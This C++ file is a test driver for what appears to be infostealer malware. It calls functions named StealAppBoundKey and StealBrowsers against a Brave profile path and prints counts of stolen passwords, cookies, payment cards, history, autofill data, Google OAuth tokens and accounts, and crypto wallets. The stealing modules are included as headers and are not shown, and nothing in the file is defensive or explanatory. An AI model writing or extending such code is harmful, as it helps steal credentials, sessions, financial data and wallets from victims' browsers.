#include "../src/modules/browser.h"
#include "../src/modules/inject.h"
#include <windows.h>
#include <cstdio>

int main() {
    const char* base = R"(C:\Users\wpopo\AppData\Local\BraveSoftware\Brave-Browser\User Data)";
    std::vector<uint8_t> ab = StealAppBoundKey(base, "brave");
    printf("appbound: size=%zu %s\n", ab.size(),
           ab.size() == 32 ? "OK" : "FALLO");
    if (!ab.empty()) {
        printf("  primeros bytes:");
        for (int i = 0; i < ab.size() && i < 4; i++) printf(" %02X", ab[i]);
        printf("\n");
    }
    BrowserOut o = StealBrowsers();
    printf("nbrowsers=%d\n", o.nbrowsers);
    for (auto& s : o.items) {
        printf("[%s] pw=%ld ck=%ld skip=%ld card=%ld hist=%ld dl=%ld bm=%ld auto=%ld "
               "oauth=%ld gacc=%ld gck=%ld flags=[%s]\n",
               s.name.c_str(), s.npw, s.nck, s.nskip, s.ncard, s.nhist, s.ndl,
               s.nbm, s.nauto, s.ngoogle, s.ngoogle_acc, s.ngoogle_ck,
               s.google_ckflags.c_str());
        printf("    pwlen=%zu cklen=%zu histlen=%zu wallets=%zu\n",
               s.passwords.size(), s.cookies.size(), s.history.size(),
               s.wallets.size());
    }
    printf("TOTALS pw=%ld ck=%ld skip=%ld card=%ld hist=%ld\n",
           o.npw, o.nck, o.nskip, o.ncard, o.nhist);
    return 0;
}
